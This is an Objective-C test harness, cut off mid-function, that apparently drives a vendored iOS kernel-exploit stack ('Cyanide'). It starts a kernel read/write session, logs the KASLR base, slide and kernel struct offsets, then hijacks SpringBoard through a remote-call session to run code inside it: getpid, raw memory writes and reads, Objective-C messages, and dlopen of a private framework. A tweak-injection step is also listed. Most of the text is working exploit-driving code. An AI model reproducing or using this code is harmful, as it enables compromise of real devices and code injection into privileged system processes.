// cyanide_minimal_bridge.m
//
// Minimal M1/M1.5 test harness for the fully vendored Cyanide beta-7 stack:
//   1. kernel_session_start()  — Cyanide's own Terminus offsets / krw_init /
//      target_profile / kaslr / kutils / ksafe path (krw-engine is NOT linked).
//   2. ONE-SHOT RemoteCall tests. Every test follows Cyanide's own non-live
//      pattern: open the SpringBoard session, enable Cyanide's live main-loop
//      pump (remote_call_set_live_main_loop_pump(true, 25)) so SpringBoard
//      stays responsive while parked, run at most one operation, turn the
//      pump off and STOP the session immediately. The session is never left
//      held after the result.
//      On iPhone18,3 / 24B156 the session is Cyanide's Duo general session
//      (TerminusDuoGeneralSessionStartWithLogger); the TaskRop
//      init_remote_call("SpringBoard", false) path is the non-Duo fallback.
//
// Why the pump and one-shot: the Duo general session parks SpringBoard's main
// thread. The vendored Duo code has a hold budget (12 s) / release break (3 s)
// / hard limit (45 s); without the live main-loop pump the 2026-12-30 21:15
// device run became extremely heavy/frozen (the owner turned the screen off
// with the power button -> TARGET_GONE held_s=75.3). Cyanide's SettingsViewController
// enables remote_call_set_live_main_loop_pump(true, 25) while a local Duo
// session is open so SpringBoard's main run loop runs in 25 ms slices between
// remote calls. This harness enables the same pump right after init, disables
// it before stop, and still stops the session immediately after the test like
// Cyanide's non-live run and its Duo r_* self-test (start -> calls -> stop).
//
// Duo worker is one connection per app process (TerminusDuoSessionUsedUp()):
// after a session is started and stopped, the same app process cannot start a
// second one. Each one-shot test therefore consumes the single session of the
// app launch; the UI tells the owner to force-quit and reopen for the next step.
//
// All Cyanide printf/log_user output is routed by LogTextView.h's printf macro
// into log_write(), which writes + fsyncs both Documents logs immediately.

#import "cyanide_minimal.h"

#import "../vendor/cyanide/Cyanide/kexploit/kernel_session.h"
#import "../vendor/cyanide/Cyanide/kexploit/krw.h"
#import "../vendor/cyanide/Cyanide/kexploit/ksafe.h"
#import "../vendor/cyanide/Cyanide/kexploit/kutils.h"
#import "../vendor/cyanide/Cyanide/kexploit/offsets.h"
#import "../vendor/cyanide/Cyanide/kexploit/terminus_backend.h"
#import "../vendor/cyanide/Cyanide/kexploit/terminus_duo_selftest.h"
#import "../vendor/cyanide/Cyanide/kexploit/terminus_sbx.h"
#import "../vendor/cyanide/Cyanide/terminus/sources/krw/krw.h"
#import "../vendor/cyanide/Cyanide/terminus/sources/krw/duo_milestone.h"
#import "../vendor/cyanide/Cyanide/TaskRop/RemoteCall.h"
#import "../vendor/cyanide/Cyanide/tweaks/remote_objc.h"

#import <Foundation/Foundation.h>
#import <dispatch/dispatch.h>
#import <dlfcn.h>
#import <errno.h>
#import <signal.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <time.h>
#import <unistd.h>

typedef NS_ENUM(NSInteger, KRECyanideOneShotStep) {
    KRECyanideOneShotStepInitStop = 0,
    KRECyanideOneShotStepGetpid,
    KRECyanideOneShotStepMemory,
    KRECyanideOneShotStepAppWindows,
    KRECyanideOneShotStepViewSetTag,
    KRECyanideOneShotStepProcessInfo,
    KRECyanideOneShotStepHoldPump,
    KRECyanideOneShotStepBatch2c2f,
    KRECyanideOneShotStepInjectTweak,
    KRECyanideOneShotStepHostedWindow,
};

// SpringBoard-side state kept for the Hosted Window Test (keep-session mode):
// the SBSAccessibilityWindowHostingController instance and context id, so the
// Stop button can call unregisterWindowWithContextID: while the Duo session is
// still open. Only touched from the single work-queue session thread.
static uint64_t gKRWHostedCtrl = 0;
static unsigned int gKRWHostedContextId = 0;
static int gKRWHostedCtrlPID = 0;

static NSString *KRECyanideHex(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

static uint64_t KRECyanideNowNs(void) {
    return (uint64_t)clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
}

static NSString *KRECyanideSysctlString(const char *name) {
    char buffer[256] = {0};
    size_t size = sizeof(buffer) - 1;
    if (!name || sysctlbyname(name, buffer, &size, NULL, 0) != 0) return @"?";
    return [NSString stringWithUTF8String:buffer] ?: @"?";
}

static void KRECyanideLogOffsets(void) {
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[offsets] t1sz_boot=%llu smr_base=%llu | thread_t_tro=0x%x thread_ro_proc=0x%x thread_ro_task=0x%x options=0x%x machine_flags=0x%x kstackptr=0x%x cpu_data=0x%x rop_pid=0x%x jop_pid=0x%x mutex=0x%x ctid=0x%x ast=0x%x exc_reason=0x%x exc_type=0x%x exc_code=0x%x task_threads=0x%x task_itk_space=0x%x task_exc_guard=0x%x task_map=0x%x proc_pid=0x%x proc_ro=0x%x proc_ro_task=0x%x proc_ro_ucred=0x%x proc_name=0x%x arm_kernel_saved_state_sp=0x%x ipc_space_table=0x%x ipc_entry_object=0x%x sizeof_ipc_entry=0x%x ipc_port_kobject=0x%x",
        (unsigned long long)t1sz_boot, (unsigned long long)smr_base,
        off_thread_t_tro, off_thread_ro_tro_proc, off_thread_ro_tro_task,
        off_thread_options, off_thread_machine_flags,
        off_thread_machine_kstackptr, off_thread_machine_cpu_data,
        off_thread_machine_rop_pid, off_thread_machine_jop_pid,
        off_thread_mutex_lck_mtx_data, off_thread_ctid, off_thread_ast,
        off_thread_mach_exc_info_os_reason,
        off_thread_mach_exc_info_exception_type,
        off_thread_mach_exc_info_code, off_task_threads_next,
        off_task_itk_space, off_task_task_exc_guard, off_task_map,
        off_proc_p_pid, off_proc_p_proc_ro, off_proc_ro_pr_task,
        off_proc_ro_p_ucred, off_proc_p_name, off_arm_kernel_saved_state_sp,
        off_ipc_space_is_table, off_ipc_entry_ie_object, sizeof_ipc_entry,
        off_ipc_port_ip_kobject]);
}

// Records the state that RemoteCall init depends on: kernel base/slide, the
// MTE decision made by Cyanide (gKernelUsesMTE / device_has_mte), target
// profile, ksafe availability, target process and the full offset table.
// Read-only: this only reads globals and logs them, it never rewrites tags.
static void KRECyanideLogInitState(NSString *phase) {
    BOOL ready = kernel_session_ready() ? YES : NO;
    uint64_t base = 0, slide = 0;
    if (ready) {
        KRWInfo info = krw_info();
        base = info.kernelBase;
        slide = info.kernelSlide;
    }
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] %@: target=SpringBoard useMigFilterBypass=false kernel_ready=%d kernel_base=%@ kernel_slide=%@ gKernelUsesMTE=%d device_has_mte=%d profile=%@ ksafe=%d remote_call_pid=%d local_state=%d t1sz_boot=%llu smr_base=%llu",
        phase,
        ready ? 1 : 0,
        KRECyanideHex(base), KRECyanideHex(slide),
        gKernelUsesMTE ? 1 : 0, device_has_mte() ? 1 : 0,
        @(terminus_backend_profile_name() ?: "?"),
        ksafe_available() ? 1 : 0,
        remote_call_current_pid(),
        remote_call_has_local_state() ? 1 : 0,
        (unsigned long long)t1sz_boot, (unsigned long long)smr_base]);
    KRECyanideLogOffsets();
}

// Lifecycle state of the Duo/RemoteCall session. Logged before start, after
// start, after stop and from the +30 s / +60 s post-stop checks so the device
// log shows that the session was released and is not held.
static void KRECyanideLogSessionState(NSString *phase) {
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] %@: duo_active=%d duo_mgr_active=%d remote_call_duo=%d local_state=%d remote_call_pid=%d used_up=%d cleanup_requires_reboot=%d reopen_suffices=%d loss=%d",
        phase,
        TerminusDuoGeneralSessionActive() ? 1 : 0,
        krw_duo_general_session_active() ? 1 : 0,
        remote_call_duo_session_active() ? 1 : 0,
        remote_call_has_local_state() ? 1 : 0,
        remote_call_current_pid(),
        TerminusDuoSessionUsedUp() ? 1 : 0,
        TerminusDuoCleanupRequiresReboot() ? 1 : 0,
        TerminusDuoCleanupReopenSuffices() ? 1 : 0,
        (int)krw_duo_general_session_loss()]);
}

static BOOL KRECyanideProcessAlive(pid_t pid) {
    if (pid <= 1) return NO;
    errno = 0;
    int result = kill(pid, 0);
    if (result == 0) return YES;
    // EPERM means the process exists but belongs to another sandbox/uid.
    return errno == EPERM;
}

static NSString *KRECyanideStepName(KRECyanideOneShotStep step) {
    switch (step) {
        case KRECyanideOneShotStepInitStop: return @"init-stop";
        case KRECyanideOneShotStepGetpid: return @"getpid";
        case KRECyanideOneShotStepMemory: return @"malloc-write-read-free";
        case KRECyanideOneShotStepAppWindows: return @"sharedApplication-windows";
        case KRECyanideOneShotStepViewSetTag: return @"UIView-setTag";
        case KRECyanideOneShotStepProcessInfo: return @"NSProcessInfo-processIdentifier";
        case KRECyanideOneShotStepHoldPump: return @"hold-20s-live-pump";
        case KRECyanideOneShotStepBatch2c2f: return @"batch-2c-2f";
        case KRECyanideOneShotStepInjectTweak: return @"inject-tweak-all-variants";
        case KRECyanideOneShotStepHostedWindow: return @"hosted-window-register";
    }
    return @"unknown";
}

// Cyanide defines this in its SettingsViewController (launchd persistent-helper
// install path). The minimal M1 build never installs a helper; terminus_backend.m
// only references it from terminus_backend_transition_to_helper(), which is not
// used by kernel_session_start()/Duo session start.
bool terminus_backend_install_helper_with_handoff(bool handoff) {
    (void)handoff;
    KRECyanideMinimalLogLine(@"[compat] terminus_backend_install_helper_with_handoff: not supported in minimal M1 build");
    return false;
}

NSDictionary<NSString *, id> *KRECyanideMinimalKernelStart(void) {
    NSString *machine = KRECyanideSysctlString("hw.machine");
    NSString *version = KRECyanideSysctlString("kern.osproductversion");
    NSString *build = KRECyanideSysctlString("kern.osversion");
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M0] === kernel_session_start begin: %@ / iOS %@ (%@) ===",
        machine, version, build]);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M0] terminus_backend_target_supported=%d profile=%@ (before offsets_init)",
        terminus_backend_target_supported() ? 1 : 0,
        @(terminus_backend_profile_name() ?: "?")]);

    int rc = kernel_session_start();
    BOOL ready = kernel_session_ready() ? YES : NO;
    BOOL active = terminus_backend_is_active() ? YES : NO;
    uint64_t base = 0, slide = 0;
    if (ready) {
        KRWInfo info = krw_info();
        base = info.kernelBase;
        slide = info.kernelSlide;
    }
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M0] kernel_session_start rc=%d kernel_ready=%d backend_active=%d ksafe=%d profile=%@",
        rc, ready ? 1 : 0, active ? 1 : 0,
        ksafe_available() ? 1 : 0,
        @(terminus_backend_profile_name() ?: "?")]);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M0] kernel_base=%@ kernel_slide=%@ (carrier details in [KRW] lines above)",
        KRECyanideHex(base), KRECyanideHex(slide)]);
    KRECyanideLogOffsets();
    if (ready) {
        NSString *layoutError = nil;
        BOOL layoutOK = TerminusDynamicLayoutSelfTest(&layoutError);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M0] TerminusDynamicLayoutSelfTest=%d error=%@ (read-only; no handler/dispatch)",
            layoutOK ? 1 : 0, layoutError ?: @"none"]);
    }
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M0] === kernel_session_start end: rc=%d ready=%d ===",
        rc, ready ? 1 : 0]);

    return @{
        @"rc": @(rc),
        @"ok": @(rc == 0 && ready),
        @"kernel_ready": @(ready),
        @"backend_active": @(active),
        @"kernel_base": KRECyanideHex(base),
        @"kernel_slide": KRECyanideHex(slide),
        @"profile": @(terminus_backend_profile_name() ?: "?"),
        @"machine": machine,
        @"version": version,
        @"build": build,
    };
}

#pragma mark - RemoteCall session start / stop (Cyanide paths)

// Opens the SpringBoard RemoteCall session exactly as Cyanide beta-7 does on
// this target: Duo general session when supported, else TaskRop
// init_remote_call("SpringBoard", false). No remote operation is performed
// here beyond what Cyanide's own start routine does internally.
static BOOL KRECyanideStartRemoteSession(BOOL *usedDuoOut,
                                         NSString **pathOut,
                                         NSString **errorOut) {
    if (!kernel_session_ready()) {
        KRECyanideMinimalLogLine(@"[M1] refused: kernel_session_ready()=0; run Step 1 (kernel_session_start) first");
        if (errorOut) *errorOut = @"kernel_session_ready() is false";
        return NO;
    }
    BOOL duoSupported = TerminusDuoRemoteCallSupported() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] kernel_ready=1 ksafe=%d profile=%@ target_supported=%d | TerminusDuoRemoteCallSupported=%d springboard_session_supported=%d krw_duo_supported=%d usedUp=%d",
        ksafe_available() ? 1 : 0,
        @(terminus_backend_profile_name() ?: "?"),
        terminus_backend_target_supported() ? 1 : 0,
        duoSupported ? 1 : 0,
        terminus_backend_springboard_session_supported() ? 1 : 0,
        krw_duo_remotecall_milestone_is_supported() ? 1 : 0,
        TerminusDuoSessionUsedUp() ? 1 : 0]);
    KRECyanideLogInitState(@"pre-init state");
    KRECyanideLogSessionState(@"pre-init session state");

    if (duoSupported) {
        if (usedDuoOut) *usedDuoOut = YES;
        if (pathOut) *pathOut = @"terminus-duo-general-session";
        KRECyanideMinimalLogLine(@"[M1] path=terminus-duo-general-session (Cyanide beta-7 actual 42-bit Duo path; TaskRop init_remote_call is the non-Duo fallback and is NOT called)");
        NSString *duoError = nil;
        BOOL started = TerminusDuoGeneralSessionStartWithLogger(
            ^(NSString *line) {
                if (line.length) {
                    KRECyanideMinimalLogLine([@"[duo] "
                        stringByAppendingString:line]);
                }
            }, &duoError);
        BOOL duoActive = krw_duo_general_session_active() ? YES : NO;
        BOOL rcSessionActive = remote_call_duo_session_active() ? YES : NO;
        BOOL localState = remote_call_has_local_state() ? YES : NO;
        pid_t duoPID = krw_duo_general_session_pid();
        uint64_t duoGeneration = krw_duo_general_session_generation();
        int rcPID = remote_call_current_pid();
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] TerminusDuoGeneralSessionStart=%d error=%@ duoSessionActive=%d remoteCallDuoActive=%d localState=%d duoPID=%d generation=%llu remote_call_pid=%d",
            started ? 1 : 0, duoError ?: @"none", duoActive ? 1 : 0,
            rcSessionActive ? 1 : 0, localState ? 1 : 0, duoPID,
            (unsigned long long)duoGeneration, rcPID]);
        if (started) {
            // Cyanide's local Duo session lets SpringBoard's main run loop run
            // between remote calls while a session is open
            // (SettingsViewController settings_terminus_live_pump_refresh uses
            // remote_call_set_live_main_loop_pump(needed, 25)). Enable it right
            // after init so the target stays responsive for the short hold and
            // the device does not freeze while the thread is parked.
            remote_call_set_live_main_loop_pump(true, 25);
            KRECyanideMinimalLogLine(@"[M1] live_main_loop_pump=on slice_ms=25 (remote_call_set_live_main_loop_pump(true,25) right after init; Cyanide live-pump behavior)");
        }
        if (!started) {
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M1] Duo session start FAILED (no session was opened): usedUp=%d cleanup_requires_reboot=%d",
                TerminusDuoSessionUsedUp() ? 1 : 0,
                TerminusDuoCleanupRequiresReboot() ? 1 : 0]);
            if (errorOut) *errorOut = duoError.length ? duoError :
                @"TerminusDuoGeneralSessionStart failed";
        }
        return started;
    }

    // Non-Duo fallback: TaskRop init_remote_call, matching Cyanide's
    // SettingsViewController attempt settings (3 target threads, 5s then 12s).
    if (usedDuoOut) *usedDuoOut = NO;
    if (pathOut) *pathOut = @"taskrop-init_remote_call";
    KRECyanideMinimalLogLine(@"[M1] path=taskrop init_remote_call(\"SpringBoard\", false) fallback (Duo not supported on this target)");
    remote_call_set_next_init_target_threads("SpringBoard", 3);
    int rc = -1;
    int timeoutMS = 5000;
    for (int attempt = 1; attempt <= 2; ++attempt) {
        timeoutMS = (attempt == 1) ? 5000 : 12000;
        rc = init_remote_call_with_first_exception_timeout("SpringBoard", false,
                                                           timeoutMS);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M1] init_remote_call attempt %d/2 timeout_ms=%d rc=%d",
            attempt, timeoutMS, rc]);
        if (rc == 0) break;
        if (attempt < 2) usleep(500000);
    }
    RemoteCallInitFailure failure = remote_call_last_init_failure();
    const char *failureDesc = remote_call_init_failure_description(failure);
    NSString *failureText = failureDesc ?
        [NSString stringWithUTF8String:failureDesc] : @"";
    BOOL hasState = remote_call_has_local_state() ? YES : NO;
    int remotePID = remote_call_current_pid();
    uint64_t generation = remote_call_current_process_generation();
    BOOL lastOK = remote_call_last_call_ok() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] TaskRop init result rc=%d failure=%llu (%@) failure_pid=%u local_state=%d target_pid=%d generation=%llu last_call_ok=%d",
        rc, (unsigned long long)failure, failureText,
        remote_call_last_init_failure_pid(), hasState ? 1 : 0,
        remotePID, (unsigned long long)generation, lastOK ? 1 : 0]);
    if (rc != 0) {
        if (errorOut) *errorOut = failureText.length ? failureText :
            [NSString stringWithFormat:@"init_remote_call rc=%d", rc];
        return NO;
    }
    return YES;
}

// Stops the Duo general session immediately. TerminusDuoGeneralSessionStop()
// brings the session thread back to RCRunDuoRemoteCall cleanup, which restores
// SpringBoard's thread state / exception handler and machine flags. Returns YES
// when the session is fully inactive and no reboot latch was set.
static BOOL KRECyanideStopDuoSession(int *rcOut) {
    // Turn the live pump off before releasing the session (Cyanide refreshes it
    // to OFF whenever no live tweak needs it).
    remote_call_set_live_main_loop_pump(false, 25);
    KRECyanideMinimalLogLine(@"[M1] live_main_loop_pump=off requested slice_ms=25 before stop");
    KRECyanideMinimalLogLine(@"[M1] STOP begin: TerminusDuoGeneralSessionStop()");
    TerminusDuoGeneralSessionStop();
    BOOL inactive = !TerminusDuoGeneralSessionActive() &&
                    !krw_duo_general_session_active() &&
                    !remote_call_duo_session_active() &&
                    !remote_call_has_local_state();
    BOOL requiresReboot = TerminusDuoCleanupRequiresReboot() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] STOP done: duoActive=%d duoMgrActive=%d remoteCallDuo=%d localState=%d usedUp=%d requiresReboot=%d reopenSuffices=%d loss=%d",
        TerminusDuoGeneralSessionActive() ? 1 : 0,
        krw_duo_general_session_active() ? 1 : 0,
        remote_call_duo_session_active() ? 1 : 0,
        remote_call_has_local_state() ? 1 : 0,
        TerminusDuoSessionUsedUp() ? 1 : 0,
        requiresReboot ? 1 : 0,
        TerminusDuoCleanupReopenSuffices() ? 1 : 0,
        (int)krw_duo_general_session_loss()]);
    if (rcOut) *rcOut = (inactive && !requiresReboot) ? 0 : -1;
    return inactive && !requiresReboot;
}

static BOOL KRECyanideStopTaskRopSession(int *rcOut) {
    KRECyanideMinimalLogLine(@"[M1] STOP begin: destroy_remote_call()");
    int rc = destroy_remote_call();
    BOOL inactive = !remote_call_has_local_state();
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] STOP done: destroy_remote_call rc=%d localState=%d remote_call_pid=%d",
        rc, remote_call_has_local_state() ? 1 : 0,
        remote_call_current_pid()]);
    if (rcOut) *rcOut = rc;
    return rc == 0 && inactive;
}

#pragma mark - One-shot operations (run inside the short-lived session)

static void KRECyanideRunGetpidOp(BOOL *okOut, NSString **detailOut) {
    pid_t expected = krw_duo_general_session_pid();
    if (expected <= 1) expected = remote_call_current_pid();
    uint64_t remotePid = do_remote_call_stable(5, "getpid",
                                               0, 0, 0, 0, 0, 0, 0, 0);
    BOOL callOK = remote_call_last_call_ok() ? YES : NO;
    BOOL match = callOK && remotePid != 0 && (pid_t)remotePid == expected;
    if (okOut) *okOut = match;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"getpid=%llu expected_pid=%d match=%d call_ok=%d",
        (unsigned long long)remotePid, (int)expected,
        match ? 1 : 0, callOK ? 1 : 0];
}

static void KRECyanideRunMemoryOp(BOOL *okOut, NSString **detailOut) {
    uint64_t buffer = do_remote_call_stable(5, "malloc",
                                            0x40, 0, 0, 0, 0, 0, 0, 0);
    BOOL mallocOK = (buffer != 0) && remote_call_last_call_ok();
    BOOL writeOK = NO, readOK = NO, match = NO, freeOK = NO;
    uint64_t freeRet = 0;
    if (buffer) {
        uint8_t pattern[0x40];
        uint8_t readback[0x40];
        memset(pattern, 0x5a, sizeof(pattern));
        memset(readback, 0xcc, sizeof(readback));
        writeOK = remote_write(buffer, pattern, sizeof(pattern)) ? YES : NO;
        readOK = remote_read(buffer, readback, sizeof(readback)) ? YES : NO;
        match = (readOK && memcmp(pattern, readback, sizeof(pattern)) == 0) ? YES : NO;
        freeRet = do_remote_call_stable(5, "free", buffer,
                                        0, 0, 0, 0, 0, 0, 0);
        freeOK = remote_call_last_call_ok() ? YES : NO;
    }
    BOOL ok = mallocOK && writeOK && readOK && match && freeOK;
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"malloc=0x%llx malloc_ok=%d write_ok=%d read_ok=%d pattern_match=%d free_ok=%d free_ret=0x%llx",
        (unsigned long long)buffer, mallocOK ? 1 : 0,
        writeOK ? 1 : 0, readOK ? 1 : 0, match ? 1 : 0,
        freeOK ? 1 : 0, (unsigned long long)freeRet];
}

static void KRECyanideRunAppWindowsOp(BOOL *okOut, NSString **detailOut) {
    // Follow Cyanide's own tweak pattern: UIApplication queries on SpringBoard's
    // main thread (r_msg2_main), using the unmodified remote_objc bridge.
    uint64_t cls = r_class("UIApplication");
    BOOL clsOK = cls != 0;
    uint64_t app = cls ? r_msg2_main(cls, "sharedApplication", 0, 0, 0, 0) : 0;
    BOOL appOK = (app != 0) && r_last_main_ok();
    uint64_t windows = app ? r_msg2_main(app, "windows", 0, 0, 0, 0) : 0;
    BOOL windowsOK = (windows != 0) && r_last_main_ok();
    uint64_t count = 0;
    BOOL countOK = NO;
    if (windows) {
        // remote_objc notes -windows / -subviews must be read on main; keep the
        // follow-up queries on main as well.
        count = r_msg2_main(windows, "count", 0, 0, 0, 0);
        countOK = r_last_main_ok() ? YES : NO;
    }
    uint64_t nsArrayCls = windows ? r_class("NSArray") : 0;
    BOOL isArrayOK = NO;
    if (windows && nsArrayCls) {
        uint64_t v = r_msg2_main(windows, "isKindOfClass:", nsArrayCls,
                                 0, 0, 0);
        isArrayOK = r_last_main_ok() && ((v & 0xff) != 0);
    }
    uint64_t first = windows ? r_msg2_main(windows, "firstObject",
                                           0, 0, 0, 0) : 0;
    BOOL firstOK = (first != 0) && r_last_main_ok();
    uint64_t uiWindowCls = first ? r_class("UIWindow") : 0;
    BOOL firstIsWindow = NO;
    if (first && uiWindowCls) {
        uint64_t v = r_msg2_main(first, "isKindOfClass:", uiWindowCls,
                                 0, 0, 0);
        firstIsWindow = r_last_main_ok() && ((v & 0xff) != 0);
    }
    BOOL ok = clsOK && appOK && windowsOK && countOK && count > 0 && isArrayOK;
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"UIApplication=0x%llx sharedApplication=0x%llx windows=0x%llx window_count=%llu isArray=%d firstObject=0x%llx firstIsUIWindow=%d ok=%d/%d/%d/%d/%d",
        (unsigned long long)cls, (unsigned long long)app,
        (unsigned long long)windows, (unsigned long long)count,
        isArrayOK ? 1 : 0, (unsigned long long)first,
        firstIsWindow ? 1 : 0,
        clsOK ? 1 : 0, appOK ? 1 : 0, windowsOK ? 1 : 0,
        countOK ? 1 : 0, isArrayOK ? 1 : 0];
}

static void KRECyanideRunViewSetTagOp(BOOL *okOut, NSString **detailOut) {
    uint64_t cls = r_class("UIView");
    uint64_t view = 0;
    BOOL allocOK = NO, initOK = NO, setOK = NO, tagOK = NO, releaseOK = NO;
    uint64_t tag = 0;
    if (cls) {
        uint64_t alloc = r_msg2_main(cls, "alloc", 0, 0, 0, 0);
        allocOK = (alloc != 0) && r_last_main_ok();
        if (alloc) {
            view = r_msg2_main(alloc, "init", 0, 0, 0, 0);
            initOK = (view != 0) && r_last_main_ok();
        }
    }
    if (view) {
        r_msg2_main(view, "setTag:", 1337, 0, 0, 0);
        setOK = r_last_main_ok() ? YES : NO;
        tag = r_msg2(view, "tag", 0, 0, 0, 0);
        tagOK = r_last_call_ok() && (tag & 0xffffffffULL) == 1337;
        // Release on SpringBoard's main thread (never deallocate a UIView on
        // the worker thread).
        r_msg2_main(view, "release", 0, 0, 0, 0);
        releaseOK = r_last_main_ok() ? YES : NO;
    }
    BOOL ok = (cls != 0) && allocOK && initOK && setOK && tagOK && releaseOK;
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"UIView=0x%llx view=0x%llx alloc_ok=%d init_ok=%d setTag_ok=%d tag=%llu tag_ok=%d release_ok=%d",
        (unsigned long long)cls, (unsigned long long)view,
        allocOK ? 1 : 0, initOK ? 1 : 0, setOK ? 1 : 0,
        (unsigned long long)tag, tagOK ? 1 : 0, releaseOK ? 1 : 0];
}

static void KRECyanideRunProcessInfoOp(BOOL *okOut, NSString **detailOut) {
    pid_t expected = krw_duo_general_session_pid();
    if (expected <= 1) expected = remote_call_current_pid();
    uint64_t cls = r_class("NSProcessInfo");
    uint64_t info = cls ? r_msg2(cls, "processInfo", 0, 0, 0, 0) : 0;
    BOOL infoOK = (info != 0) && r_last_call_ok();
    uint64_t pid = info ? r_msg2(info, "processIdentifier", 0, 0, 0, 0) : 0;
    BOOL pidCallOK = r_last_call_ok() ? YES : NO;
    BOOL match = infoOK && pidCallOK && (pid & 0xffffffffULL) == (uint64_t)expected;
    BOOL ok = (cls != 0) && infoOK && pidCallOK && match;
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"NSProcessInfo=0x%llx processInfo=0x%llx processIdentifier=%llu expected_pid=%d call_ok=%d match=%d",
        (unsigned long long)cls, (unsigned long long)info,
        (unsigned long long)pid, (int)expected,
        pidCallOK ? 1 : 0, match ? 1 : 0];
}

// Runs 2c-2f inside one session: getpid -> malloc/write/read/free ->
// UIApplication.sharedApplication/windows/isKindOfClass: ->
// UIView alloc/init/setTag:1337/tag/release -> NSProcessInfo processIdentifier.
// Every step is logged even when an earlier step fails; the caller always
// stops the session immediately afterwards.
static void KRECyanideRunBatch2c2fOp(BOOL *okOut, NSString **detailOut) {
    BOOL getpidOK = NO;
    NSString *getpidDetail = nil;
    KRECyanideRunGetpidOp(&getpidOK, &getpidDetail);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] batch step=1/5 getpid ok=%d detail=%@",
        getpidOK ? 1 : 0, getpidDetail ?: @""]);

    BOOL memoryOK = NO;
    NSString *memoryDetail = nil;
    KRECyanideRunMemoryOp(&memoryOK, &memoryDetail);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] batch step=2/5 malloc/write/read/free ok=%d detail=%@",
        memoryOK ? 1 : 0, memoryDetail ?: @""]);

    BOOL appOK = NO;
    NSString *appDetail = nil;
    KRECyanideRunAppWindowsOp(&appOK, &appDetail);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] batch step=3/5 sharedApplication/windows/isKindOfClass ok=%d detail=%@",
        appOK ? 1 : 0, appDetail ?: @""]);

    BOOL viewOK = NO;
    NSString *viewDetail = nil;
    KRECyanideRunViewSetTagOp(&viewOK, &viewDetail);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] batch step=4/5 UIView alloc/init/setTag:1337/tag/release ok=%d detail=%@",
        viewOK ? 1 : 0, viewDetail ?: @""]);

    BOOL infoOK = NO;
    NSString *infoDetail = nil;
    KRECyanideRunProcessInfoOp(&infoOK, &infoDetail);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M1] batch step=5/5 NSProcessInfo processIdentifier ok=%d detail=%@",
        infoOK ? 1 : 0, infoDetail ?: @""]);

    BOOL ok = getpidOK && memoryOK && appOK && viewOK && infoOK;
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = [NSString stringWithFormat:
        @"batch getpid=%d memory=%d app_windows=%d view_setTag=%d processInfo=%d (see batch step 1/5..5/5 logs for returns)",
        getpidOK ? 1 : 0, memoryOK ? 1 : 0, appOK ? 1 : 0,
        viewOK ? 1 : 0, infoOK ? 1 : 0];
}

// ---------------------------------------------------------------------------
// Hosted Window Test: register the app's UIWindow CAContext from SpringBoard
// ---------------------------------------------------------------------------

typedef struct {
    uint64_t ctrlCls;
    uint64_t ctrl;
    BOOL clsFound;
    BOOL registerOK;
    BOOL invokeOK;
    BOOL invokeMainOK;
    BOOL invokeMainSent;
    BOOL invokeFallbackTried;
    BOOL invokeFallbackOK;
    BOOL unregisterSupported;
    BOOL sigFromFallback;
    uint64_t numberOfArguments;
    uint64_t methodReturnLength;
} KRECyanideHostedOpInfo;

// Looks up a class in SpringBoard: r_class (objc_getClass via do_remote_call),
// then explicit r_dlsym_call("objc_getClass"), then dlopen(SpringBoardServices)
// + objc_getClass as the last resort. Every attempt is logged.
static BOOL KRECyanideHostedLookupClass(const char *clsName, uint64_t *outCls) {
    if (!clsName) return NO;
    uint64_t cls = r_class(clsName);
    BOOL callOK = r_last_call_ok() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] class lookup r_class(\"%s\")=0x%llx call_ok=%d",
        clsName, (unsigned long long)cls, callOK ? 1 : 0]);
    if (cls) {
        if (outCls) *outCls = cls;
        return YES;
    }

    uint64_t nameBuf = r_alloc_str(clsName);
    if (nameBuf) {
        cls = r_dlsym_call(R_TIMEOUT, "objc_getClass", nameBuf,
                           0, 0, 0, 0, 0, 0, 0);
        callOK = r_last_call_ok() ? YES : NO;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] class lookup fallback r_dlsym_call(\"objc_getClass\", \"%s\")=0x%llx call_ok=%d",
            clsName, (unsigned long long)cls, callOK ? 1 : 0]);
        r_free(nameBuf);
    }
    if (cls) {
        if (outCls) *outCls = cls;
        return YES;
    }

    const char *framework =
        "/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices";
    uint64_t pathBuf = r_alloc_str(framework);
    if (pathBuf) {
        uint64_t handle = r_dlsym_call(10, "dlopen", pathBuf,
                                       2 /* RTLD_NOW */, 0, 0, 0, 0, 0, 0);
